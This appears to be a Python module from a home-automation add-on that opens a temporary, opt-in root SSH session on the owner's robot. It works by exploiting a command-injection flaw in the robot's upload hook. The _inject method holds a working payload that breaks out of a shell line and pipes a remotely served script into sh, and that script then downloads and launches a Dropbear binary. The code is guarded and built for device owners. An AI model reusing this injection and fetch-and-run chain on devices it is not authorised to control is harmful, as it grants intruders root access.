"""Temporary root shell on the robot (setup page, ingress only): a session-only SSH server under /tmp.

The robot has no SSH server binary in its read-only rootfs, but its upload hook (`fds_hook.sh`) pastes the 4/6
`pwd` value into a shell line. That is the one place where a command can be injected. This module is therefore the
one explicit, opt-in exception to guard.py's single gate: it sends a fixed 4/6 bootstrap action, never a
user-supplied command or path. The `pwd` value is built here from the add-on's own advertise_host/upload_port and a
random hex token; the target script is served only to the robot's device_ip by uploads.py and only while this
module has the matching session state. Everything else still goes through guard.py unchanged.

The session writes only to the robot's tmpfs (/tmp/.mova-rs, /tmp/.ssh/authorized_keys). Dropbear is started from
/tmp with key-only root login, no port forwarding and a pid file. Stopping removes the key line and the directory;
a reboot also removes them. Nothing is written to /data or /mnt/misc on the robot.

The session key is either the user's own OpenSSH public key (uploaded with the start request) or a fresh EC P-256
key generated with the openssl CLI already required by the add-on (SEC1 PEM). A generated private key is returned
once in the start response so the page can show and download it live; it is never stored on the add-on's disk or
logged. The state file holds only the public key and the bootstrap token. `guard.py` is not modified (production
guard hash unchanged).

Routes (provider seam, all peer class "ingress"):
    GET  /api/setup/root-shell/status   {ok, wired, option, host, port, user, active, started_at}
    POST /api/setup/root-shell/start    {confirm: "ROOT SHELL", temporary_root_ssh: true, public_key?: one
                                         OpenSSH authorized_keys line}; without public_key an EC key is generated and
                                         its private key is returned once as private_key
    POST /api/setup/root-shell/stop     {} -> stops our Dropbear, removes its key line and /tmp files

Robot-side helpers (served only to device_ip while a session is active):
    GET/HEAD /root-shell/<token>/s      bootstrap shell script
    GET/HEAD /root-shell/<token>/b      the bundled aarch64 Dropbear binary
    GET/HEAD /root-shell/<token>/x      cleanup shell script
"""
import asyncio
import base64
import binascii
import hashlib
import hmac
import ipaddress
import json
import logging
import os
import re
import secrets
import shutil
import struct
import subprocess
import time
from pathlib import Path

log = logging.getLogger(__name__)

STATE_FILE = "secrets/root_shell.json"
CONFIRM = "ROOT SHELL"
SSH_PORT = 22
START_WAIT = 12.0  # s for the robot's script to start Dropbear
STOP_WAIT = 4.0  # s for the SSH listener to disappear after cleanup
PROBE_TIMEOUT = 0.35
POLL_INTERVAL = 0.15
KEY_NAME = "mova-root-shell-key"  # no dot: download name; ssh -i accepts it
KEY_MARKER = "mova-local-root-shell-"
ROBOT_DIR = "/tmp/.mova-rs"
DROPBEAR_FILE = "root_shell_dropbear_aarch64"
DROPBEAR_SHA256 = "b796a68220067843499e4d7e283cb500807cb58e6d5d04f391770a41f65ad657"
# Fixed, harmless existing file on the robot; the 4/6 action only triggers the upload hook, whose pwd injection runs
# first. The file itself is never uploaded or modified (non-empty pwd makes fds_hook work on a /tmp copy only).
ACTION_NAME = "/etc/hostname"
INJECT_TAIL = "R2R2R2R2R2R2"  # alphanumeric placeholder so the shell line always closes cleanly
INJECT_MAX = 250  # observed limit on the injected pwd line

SESSION_RE = re.compile(r"[0-9a-f]{24}")
TOKEN_RE = re.compile(r"[0-9a-f]{32}")
KEY_TYPES = ("ssh-ed25519", "ecdsa-sha2-nistp256", "ecdsa-sha2-nistp384", "ecdsa-sha2-nistp521", "ssh-rsa")
KEY_TYPE_RE = "|".join(re.escape(t) for t in KEY_TYPES)
PUBKEY_RE = re.compile(rf"({KEY_TYPE_RE}) ([A-Za-z0-9+/]{{40,2000}}={{0,2}}) mova-local-root-shell-([0-9a-f]{{24}})")
UPLOAD_KEY_RE = re.compile(rf"({KEY_TYPE_RE}) ([A-Za-z0-9+/]{{40,2000}}={{0,2}})(?: [^\r\n]*)?")
PUBLIC_KEY_MAX = 4096
SERVE_RE = re.compile(r"/root-shell/([0-9a-f]{32})/([sxb])")
OBJECT_NAME_RE = re.compile(r"mova_root_shell_[0-9a-f]{24}_[sx]\.jpg")

BINARY_PATH = Path(__file__).with_name(DROPBEAR_FILE)


class SessionUnreadable(Exception):
    """The root-shell state file exists but does not have the expected shape."""


class KeyGenError(Exception):
    """openssl did not produce a usable session key."""


def _ok(**kw):
    return 200, {"ok": True, **kw}, {}


def _no(status, error, **kw):
    return status, {"ok": False, "error": error, **kw}, {}


def _compact(obj):
    return json.dumps(obj, separators=(",", ":"))


def _valid_ipv4(value, allow_unspecified=False):
    if not isinstance(value, str):
        return False
    try:
        addr = ipaddress.IPv4Address(value)
    except ValueError:
        return False
    return str(addr) == value and (allow_unspecified or not addr.is_unspecified)


def _pub_line_ok(line, sid=None):
    if not isinstance(line, str) or "\n" in line or "\r" in line:
        return False
    m = PUBKEY_RE.fullmatch(line)
    return m is not None and (sid is None or m[3] == sid)


def _ssh_string(data, i):
    if i + 4 > len(data):
        raise ValueError("truncated SSH key")
    n = struct.unpack(">I", data[i:i + 4])[0]
    i += 4
    if n > len(data) - i:
        raise ValueError("truncated SSH key")
    return data[i:i + n], i + n


def _uploaded_public_key(value, sid):
    """Validate one uploaded OpenSSH authorized_keys line (no options), append our cleanup marker, return it."""
    if not isinstance(value, str) or not value.strip() or len(value) > PUBLIC_KEY_MAX:
        raise ValueError("public_key must be one non-empty OpenSSH public key line of at most 4096 characters")
    line = value.strip()
    if "\n" in line or "\r" in line:
        raise ValueError("public_key must be a single line")
    m = UPLOAD_KEY_RE.fullmatch(line)
    if m is None:
        raise ValueError("public_key must be one OpenSSH line of ssh-ed25519, ecdsa-sha2-nistp256/384/521 or ssh-rsa")
    kind, b64 = m[1], m[2]
    try:
        blob = base64.b64decode(b64, validate=True)
        got_kind, i = _ssh_string(blob, 0)
        if got_kind.decode("ascii") != kind:
            raise ValueError("key type mismatch")
        if kind == "ssh-ed25519":
            raw, i = _ssh_string(blob, i)
            if len(raw) != 32 or i != len(blob):
                raise ValueError("bad ed25519 key")
        elif kind.startswith("ecdsa-sha2-"):
            curve, i = _ssh_string(blob, i)
            point, i = _ssh_string(blob, i)
            expected = {"ecdsa-sha2-nistp256": (b"nistp256", 65),
                        "ecdsa-sha2-nistp384": (b"nistp384", 97),
                        "ecdsa-sha2-nistp521": (b"nistp521", 133)}[kind]
            if curve != expected[0] or len(point) != expected[1] or point[0] != 4 or i != len(blob):
                raise ValueError("bad ecdsa key")
        else:
            exponent, i = _ssh_string(blob, i)
            modulus, i = _ssh_string(blob, i)
            if not exponent or not modulus or i != len(blob):
                raise ValueError("bad rsa key")
    except (ValueError, UnicodeDecodeError, OverflowError, binascii.Error):
        raise ValueError("public_key is not a valid OpenSSH public key line") from None
    return f"{kind} {b64} {KEY_MARKER}{sid}"


def _tlv(data, i=0):
    """One DER TLV (tag, value, next offset); raises KeyGenError on malformed input."""
    try:
        tag = data[i]
        i += 1
        length = data[i]
        i += 1
        if length & 0x80:
            n = length & 0x7F
            if n == 0 or n > 4 or i + n > len(data):
                raise KeyGenError("malformed DER length")
            length = int.from_bytes(data[i:i + n], "big")
            i += n
        end = i + length
        if end > len(data):
            raise KeyGenError("truncated DER value")
        return tag, data[i:end], end
    except IndexError:
        raise KeyGenError("truncated DER") from None


def _ec_public_line(key_bytes, marker):
    """OpenSSH authorized_keys line for an EC P-256 private key in SEC1 PEM form (openssl ecparam)."""
    openssl = shutil.which("openssl")
    if openssl is None:
        raise KeyGenError("openssl not installed")
    try:
        proc = subprocess.run([openssl, "pkey", "-pubout", "-outform", "DER"], input=key_bytes,
                              capture_output=True, timeout=30, check=False)
    except (OSError, subprocess.TimeoutExpired):
        raise KeyGenError("openssl pkey did not run") from None
    if proc.returncode != 0 or not proc.stdout:
        raise KeyGenError("openssl pkey failed")
    tag, spki, end = _tlv(proc.stdout)
    if tag != 0x30 or end != len(proc.stdout):
        raise KeyGenError("unexpected public key DER")
    tag, _alg, i = _tlv(spki)
    if tag != 0x30:
        raise KeyGenError("public key algorithm missing")
    tag, bits, i = _tlv(spki, i)
    if tag != 0x03 or i != len(spki) or len(bits) != 66 or bits[0] != 0 or bits[1] != 4:
        raise KeyGenError("unexpected EC public point")
    point = bits[1:]
    entry = lambda raw: struct.pack(">I", len(raw)) + raw  # noqa: E731
    blob = entry(b"ecdsa-sha2-nistp256") + entry(b"nistp256") + entry(point)
    return f"ecdsa-sha2-nistp256 {base64.b64encode(blob).decode()} {marker}"


def new_session_key(sid):
    """(SEC1 PEM private key bytes, authorized_keys line) for a fresh EC P-256 key; never logs either."""
    openssl = shutil.which("openssl")
    if openssl is None:
        raise KeyGenError("openssl not installed")
    try:
        proc = subprocess.run([openssl, "ecparam", "-name", "prime256v1", "-genkey", "-noout"],
                              capture_output=True, timeout=30, check=False)
    except (OSError, subprocess.TimeoutExpired):
        raise KeyGenError("openssl ecparam did not run") from None
    key = proc.stdout
    if proc.returncode != 0 or not key.startswith(b"-----BEGIN EC PRIVATE KEY-----") \
            or b"-----END EC PRIVATE KEY-----" not in key:
        raise KeyGenError("openssl did not make an EC private key")
    line = _ec_public_line(key, KEY_MARKER + sid)
    if not _pub_line_ok(line, sid):
        raise KeyGenError("unexpected public key line")
    return key, line


def _sh_single(value):
    """Quote a value for sh; values built here are already restricted, but keep the script safe by construction."""
    return "'" + value.replace("'", "'\\''") + "'"


def _script_headers(size):
    return {"Content-Type": "application/octet-stream", "Content-Length": str(size), "Cache-Control": "no-store",
            "X-Content-Type-Options": "nosniff"}


def _start_script(state, host, port):
    token, sid, public_key = state["token"], state["session"], state["public_key"]
    base = f"http://{host}:{port}/root-shell/{token}"
    key = _sh_single(public_key)
    return (
        "#!/bin/sh\n"
        "set -eu\n"
        f"D={ROBOT_DIR}\n"
        f"U={_sh_single(base)}\n"
        "mkdir -p \"$D\" /tmp/.ssh\n"
        "chmod 700 \"$D\" /tmp/.ssh\n"
        "if [ -f \"$D/pid\" ]; then kill \"$(cat \"$D/pid\")\" 2>/dev/null || true; sleep 1; fi\n"
        "rm -f \"$D/d.new\"\n"
        "if wget -qO \"$D/d.new\" \"$U/b\"; then :; "
        "elif curl -fsS -o \"$D/d.new\" \"$U/b\"; then :; "
        "else rm -f \"$D/d.new\"; exit 1; fi\n"
        "chmod 700 \"$D/d.new\"\n"
        f"H=$(sha256sum \"$D/d.new\" | awk '{{print $1}}')\n"
        f"[ \"$H\" = {_sh_single(DROPBEAR_SHA256)} ] || {{ rm -f \"$D/d.new\"; exit 1; }}\n"
        "mv -f \"$D/d.new\" \"$D/d\"\n"
        f"grep -v {_sh_single(KEY_MARKER)} /tmp/.ssh/authorized_keys > /tmp/.ssh/ak.new 2>/dev/null || true\n"
        f"printf '%s\\n' {key} >> /tmp/.ssh/ak.new\n"
        "chmod 600 /tmp/.ssh/ak.new\n"
        "mv -f /tmp/.ssh/ak.new /tmp/.ssh/authorized_keys\n"
        "K=/etc/dropbear/dropbear_rsa_host_key\n"
        "[ -f \"$K\" ] || exit 1\n"
        f"\"$D/d\" -s -g -j -k -m -E -T 3 -p {SSH_PORT} -P \"$D/pid\" -r \"$K\" >\"$D/log\" 2>&1 </dev/null &\n"
        "sleep 1\n"
        "kill -0 \"$(cat \"$D/pid\")\" 2>/dev/null\n"
    ).encode()


def _stop_script(state):
    marker = KEY_MARKER + state["session"]
    return (
        "#!/bin/sh\n"
        f"D={ROBOT_DIR}\n"
        "for P in $(ps 2>/dev/null | grep \"$D/d\" | grep -v grep | awk '{print $1}'); do "
        "kill \"$P\" 2>/dev/null || true; done\n"
        "if [ -f \"$D/pid\" ]; then kill \"$(cat \"$D/pid\")\" 2>/dev/null || true; fi\n"
        "if [ -f /tmp/.ssh/authorized_keys ]; then\n"
        f"  grep -v {_sh_single(marker)} /tmp/.ssh/authorized_keys > /tmp/.ssh/ak.new 2>/dev/null || true\n"
        "  if [ -s /tmp/.ssh/ak.new ]; then\n"
        "    chmod 600 /tmp/.ssh/ak.new\n"
        "    mv -f /tmp/.ssh/ak.new /tmp/.ssh/authorized_keys\n"
        "  else\n"
        "    rm -f /tmp/.ssh/ak.new /tmp/.ssh/authorized_keys\n"
        "    rmdir /tmp/.ssh 2>/dev/null || true\n"
        "  fi\n"
        "fi\n"
        "rm -rf \"$D\"\n"
    ).encode()


async def ssh_up(host, port=SSH_PORT, timeout=PROBE_TIMEOUT):
    """True when host:port answers with an SSH banner (one short, harmless probe)."""
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout)
    except (OSError, TimeoutError, asyncio.TimeoutError):
        return False
    try:
        try:
            banner = await asyncio.wait_for(reader.read(64), timeout)
        except (OSError, TimeoutError, asyncio.TimeoutError, asyncio.IncompleteReadError):
            return False
        return banner.startswith(b"SSH-")
    finally:
        writer.close()


async def wait_ssh(host, present, timeout, port=SSH_PORT):
    """Wait until ssh_up(host) equals present, or timeout. Uses module-level ssh_up so tests can replace it."""
    loop = asyncio.get_running_loop()
    deadline = loop.time() + timeout
    while True:
        if await ssh_up(host, port) is present:
            return True
        if loop.time() >= deadline:
            return False
        await asyncio.sleep(min(POLL_INTERVAL, max(0.0, deadline - loop.time())))


class RootShell:
    name = "root_shell"
    poll = ()
    commands = {}
    send_commands = {}

    def __init__(self, store, cfg, robot, keygen=new_session_key):
        self.store, self.cfg, self.robot = store, cfg, robot
        self._keygen = keygen
        self._lock = asyncio.Lock()
        r = "/api/setup/root-shell/"
        self.routes = {(m, r + p): (h, "ingress") for m, p, h in (
            ("GET", "status", self._status), ("POST", "start", self._start), ("POST", "stop", self._stop))}

    def configs(self, ctx):
        return ()

    def states(self, ctx):
        return {}

    # ---- files

    def _state(self):
        path = self.store.root / STATE_FILE
        if not path.exists():
            return None
        data = self.store.read_json(STATE_FILE)
        if not isinstance(data, dict):
            raise SessionUnreadable
        sid, token = data.get("session"), data.get("token")
        if not (isinstance(sid, str) and SESSION_RE.fullmatch(sid) and isinstance(token, str)
                and TOKEN_RE.fullmatch(token) and _pub_line_ok(data.get("public_key"), sid)
                and _valid_ipv4(data.get("host")) and type(data.get("created")) in (int, float)
                and type(data.get("port")) is int and data["port"] == SSH_PORT):
            raise SessionUnreadable
        return data

    def _write_state(self, state):
        directory = self.store.root / "secrets"
        directory.mkdir(mode=0o700, parents=True, exist_ok=True)
        os.chmod(directory, 0o700)
        self.store.write_atomic(STATE_FILE, _compact(state).encode())

    def _remove_state(self):
        (self.store.root / STATE_FILE).unlink(missing_ok=True)

    def _binary(self):
        data = BINARY_PATH.read_bytes()
        if hashlib.sha256(data).hexdigest() != DROPBEAR_SHA256:
            raise ValueError("bundled Dropbear binary does not match its expected hash")
        return data

    def _wired(self):
        return BINARY_PATH.is_file() and shutil.which("openssl") is not None

    # ---- robot transport (the one explicit root-shell path, outside guard.py)

    def _raw_action(self, pwd_value, object_name):
        """Ask Robot for one fixed 4/6 action (root_shell_action). Only the bootstrap/cleanup scripts use this;
        the pwd is built here, never from a request. Raises RobotOffline if the robot is not subscribed."""
        if not isinstance(pwd_value, str) or len(pwd_value) > INJECT_MAX:
            raise ValueError("root-shell pwd line is too long")
        if not isinstance(object_name, str) or OBJECT_NAME_RE.fullmatch(object_name) is None:
            raise ValueError("root-shell object name rejected")
        self.robot.root_shell_action(ACTION_NAME, object_name, pwd_value)

    def _inject(self, host, port, state, kind, sid):
        base = f"http://{host}:{port}/root-shell/{state['token']}/{kind}"
        pwd = f"A';wget -qO- {base}|sh;exit 0;PASSWD='{INJECT_TAIL}"
        self._raw_action(pwd, f"mova_root_shell_{sid}_{kind}.jpg")

    # ---- robot-side HTTP assets (uploads.py calls serve while state matches)

    def serve(self, req, from_device):
        if req.method not in ("GET", "HEAD"):
            return None
        m = SERVE_RE.fullmatch(req.path)
        if m is None:
            return 404, "not found", {}
        if not from_device:
            return 403, "forbidden", {}
        try:
            state = self._state()
        except SessionUnreadable:
            return 404, "not found", {}
        if state is None or not hmac.compare_digest(state["token"], m[1]):
            return 404, "not found", {}
        try:
            if m[2] == "b":
                body = self._binary()
            elif m[2] == "s":
                host, port = self.cfg.advertise_host, self.cfg.upload_http_port
                if not _valid_ipv4(host) or type(port) is not int or not 1 <= port <= 65535:
                    return 409, "root shell staging is not configured", {}
                body = _start_script(state, host, port)
            else:
                body = _stop_script(state)
        except OSError:
            return 404, "not found", {}
        except ValueError:
            return 500, "internal error", {}
        headers = _script_headers(len(body))
        if m[2] == "b":
            headers["Content-Type"] = "application/octet-stream"
        else:
            headers["Content-Type"] = "text/x-shellscript; charset=utf-8"
        return 200, body, headers

    # ---- routes

    async def _status(self, ctx, req, body):
        try:
            state = self._state()
        except SessionUnreadable:
            return _no(409, "the root shell session state cannot be read; remove /data/secrets/root_shell.json")
        robot_host = state.get("host") if state is not None else (
            getattr(self.cfg, "root_shell_host", "") or getattr(self.cfg, "device_ip", ""))
        return _ok(wired=self._wired(), option=bool(getattr(self.cfg, "root_shell", False)),
                   host=robot_host if _valid_ipv4(robot_host) else "", port=SSH_PORT, user="root",
                   active=state is not None, started_at=state.get("created") if state else None)

    def _target(self, state=None):
        """(robot IPv4, advertise_host IPv4, upload port) for a robot injection, or an error string. The SSH host is
        root_shell_host when set (when a NAT or forwarder sits between add-on and robot, device_ip is the peer the
        robot's connections arrive from), else device_ip. device_ip must be a valid IPv4 because uploads.py uses it
        as the only peer allowed to fetch the bootstrap scripts."""
        robot_host = state.get("host") if state is not None else (
            getattr(self.cfg, "root_shell_host", "") or getattr(self.cfg, "device_ip", ""))
        peer = getattr(self.cfg, "device_ip", "")
        adv_host, port = getattr(self.cfg, "advertise_host", ""), getattr(self.cfg, "upload_http_port", None)
        if not _valid_ipv4(robot_host):
            return None, "set root_shell_host (or device_ip) to the robot's IPv4 address"
        if not _valid_ipv4(peer):
            return None, "set device_ip to the robot's IPv4 address (or the peer its connections arrive from)"
        if not _valid_ipv4(adv_host) or type(port) is not int or not 1 <= port <= 65535:
            return None, "advertise_host and upload_http_port must be set to serve the bootstrap script"
        return (robot_host, adv_host, port), None

    async def _start(self, ctx, req, body):
        if not getattr(self.cfg, "root_shell", False):
            return _no(403, "the add-on option root_shell is off")
        keys = set(body)
        if not ({"confirm", "temporary_root_ssh"} <= keys <= {"confirm", "temporary_root_ssh", "public_key"}) \
                or body["confirm"] != CONFIRM or body["temporary_root_ssh"] is not True:
            return _no(400, 'type ROOT SHELL to confirm (confirm: "ROOT SHELL") and send temporary_root_ssh: true, '
                            "optionally with one OpenSSH public_key line, nothing else")
        async with self._lock:
            try:
                if self._state() is not None:
                    return _no(409, "a root shell session is already active; stop it first")
            except SessionUnreadable:
                return _no(409, "the root shell session state cannot be read; remove /data/secrets/root_shell.json")
            target, why = self._target()
            if target is None:
                return _no(409, why)
            ip, host, port = target
            if not self._wired():
                return _no(503, "openssl or the bundled Dropbear binary is not available")
            if await ssh_up(ip):
                return _no(409, "an SSH server is already listening on the robot; stop it first")
            sid, token = secrets.token_hex(12), secrets.token_hex(16)
            private_key = None
            if "public_key" in body:
                try:
                    public_key = _uploaded_public_key(body["public_key"], sid)
                except ValueError as e:
                    return _no(400, str(e))
                source = "uploaded"
            else:
                try:
                    key, public_key = await asyncio.to_thread(self._keygen, sid)
                except KeyGenError:
                    return _no(500, "could not generate a session key: openssl failed")
                private_key = key.decode("ascii")
                source = "generated"
            state = {"session": sid, "token": token, "public_key": public_key, "host": ip, "created": time.time(),
                     "port": SSH_PORT}
            self._write_state(state)
            try:
                self._inject(host, port, state, "s", sid)
                up = await wait_ssh(ip, True, START_WAIT)
            except BaseException:
                self._remove_state()
                raise
            if not up:
                # best effort: remove whatever the bootstrap may have left before dropping local state
                try:
                    self._inject(host, port, state, "x", sid)
                except Exception as e:  # the robot may already be offline; only the type is logged
                    log.info("root shell cleanup after failed start could not be sent (%s)", type(e).__name__)
                self._remove_state()
                log.info("root shell session did not start")
                return _no(502, "the robot did not start the SSH server; nothing is left on the robot")
            log.info("root shell session started (port %d, %s key)", SSH_PORT, source)  # never key material or pwd
            ok = dict(active=True, host=ip, port=SSH_PORT, user="root", key_source=source,
                      ssh_command=(f"ssh -i {KEY_NAME} -p {SSH_PORT} root@{ip}" if source == "generated"
                                   else f"ssh -p {SSH_PORT} root@{ip}"))
            if source == "generated":
                ok.update(key_name=KEY_NAME, private_key=private_key)
            return _ok(**ok)

    async def _stop(self, ctx, req, body):
        if body:
            return _no(400, "takes no parameters")
        async with self._lock:
            try:
                state = self._state()
            except SessionUnreadable:
                return _no(409, "the root shell session state cannot be read; remove /data/secrets/root_shell.json")
            if state is None:
                return _ok(active=False)
            target, why = self._target(state)
            if target is None:
                return _no(409, why)
            ip, host, port = target
            self._inject(host, port, state, "x", state["session"])  # raises RobotOffline -> web answers 503
            if not await wait_ssh(ip, False, STOP_WAIT):
                return _no(502, "the SSH server still answers; the session was not stopped. Try again")
            self._remove_state()
            log.info("root shell session stopped")
            return _ok(active=False)
